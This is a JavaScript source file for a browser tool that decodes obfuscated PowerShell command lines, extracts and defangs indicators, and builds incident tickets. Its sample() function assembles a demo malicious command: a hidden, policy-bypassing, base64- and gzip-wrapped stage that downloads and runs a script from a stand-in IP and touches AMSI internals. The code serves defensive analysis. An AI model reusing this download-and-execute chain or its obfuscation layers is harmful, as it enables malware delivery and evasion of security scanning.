import { defangIndicator } from "../lib/ioc.js";
import { decodePowerShell } from "../lib/powershell.js";
import { $, copyButton, empty, errorBox, findingsList, h, iocActions, live, sendToMenu, ticketButton } from "../ui.js";

const utf16b64 = (s) => {
  const bytes = new Uint8Array(s.length * 2);
  for (let i = 0; i < s.length; i++) { bytes[i * 2] = s.charCodeAt(i) & 255; bytes[i * 2 + 1] = s.charCodeAt(i) >> 8; }
  return btoa(String.fromCharCode(...bytes));
};

async function gzipB64(text) {
  const stream = new Blob([text]).stream().pipeThrough(new CompressionStream("gzip"));
  const bytes = new Uint8Array(await new Response(stream).arrayBuffer());
  return btoa(String.fromCharCode(...bytes));
}

async function sample() {
  const stage2 = "$c=New-Object Net.WebClient;$c.Headers.Add('User-Agent','Mozilla/5.0');IEX $c.DownloadString('http://198.51.100.77/a.ps1');[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')";
  const stage1 = `IEX(New-Object IO.StreamReader(New-Object IO.Compression.GzipStream((New-Object IO.MemoryStream(,[Convert]::FromBase64String('${await gzipB64(stage2)}'))),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`;
  return `"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoP -NonI -W Hidden -Exec Bypass -enc ${utf16b64(stage1)}`;
}

let runId = 0;
async function render() {
  const raw = $("#input").value;
  const id = ++runId;
  if (!raw.trim()) {
    $("#results").replaceChildren(empty("Paste a command line above."));
    return;
  }
  let r;
  try {
    r = await decodePowerShell(raw);
  } catch (err) {
    if (id === runId) $("#results").replaceChildren(errorBox(`Could not decode: ${err.message}`));
    return;
  }
  if (id !== runId) return; // a newer input arrived while decoding
  const typed = [
    ...r.iocs.url.map((value) => ({ type: "url", value })),
    ...r.iocs.ipv4.map((value) => ({ type: "ipv4", value })),
    ...r.iocs.domain.filter((d) => !r.iocs.url.some((u) => u.includes(d))).map((value) => ({ type: "domain", value })),
  ];
  const iocs = typed.map((i) => i.value);
  const findings = r.flags.map((f) => ({ ...f, title: f.message }));
  const high = findings.filter((f) => f.severity === "high").length;
  const ticket = () => ({
    summary: `${high ? `${high} high-severity behaviour${high === 1 ? "" : "s"}` : "No high-severity behaviour"} after ${r.layers.length} decoding layer${r.layers.length === 1 ? "" : "s"}`,
    findings,
    iocs: typed,
    notes: `Decoded script (final layer):\n${r.final.length > 1500 ? `${r.final.slice(0, 1500)}…` : r.final}`,
  });
  $("#results").replaceChildren(
    h(
      "div.cols",
      {},
      h("div.panel", {}, h("div.toolbar.top", {}, h("h2", {}, "Behaviour"), h("span.spacer"), ticketButton(ticket)), findingsList(findings)),
      h(
        "div.panel",
        {},
        h("h2", {}, "Indicators"),
        iocs.length ? h("ul.ioc-list", {}, typed.map((i) => h("li", {}, h("span", {}, defangIndicator(i.value)), iocActions(i.value, i.type)))) : empty("No URLs, IPs or domains found."),
        iocs.length ? h("div.toolbar", {}, copyButton(() => iocs.map(defangIndicator).join("\n"), "Copy defanged")) : null,
      ),
    ),
    h(
      "div.panel",
      {},
      h("h2", {}, `Decoded (${r.layers.length} layer${r.layers.length > 1 ? "s" : ""})`),
      r.layers.map((l, i) =>
        h("div.layer", {}, h("div.layer-label", {}, `${i + 1}. ${l.label}`, copyButton(l.text), i === r.layers.length - 1 ? sendToMenu(l.text, "command", "Send decoded to") : null), h("pre.output", {}, l.text)),
      ),
    ),
  );
}

$("#sample").addEventListener("click", async () => { $("#input").value = await sample(); render(); });
$("#clear").addEventListener("click", () => { $("#input").value = ""; render(); });
live([$("#input")], render, 200);
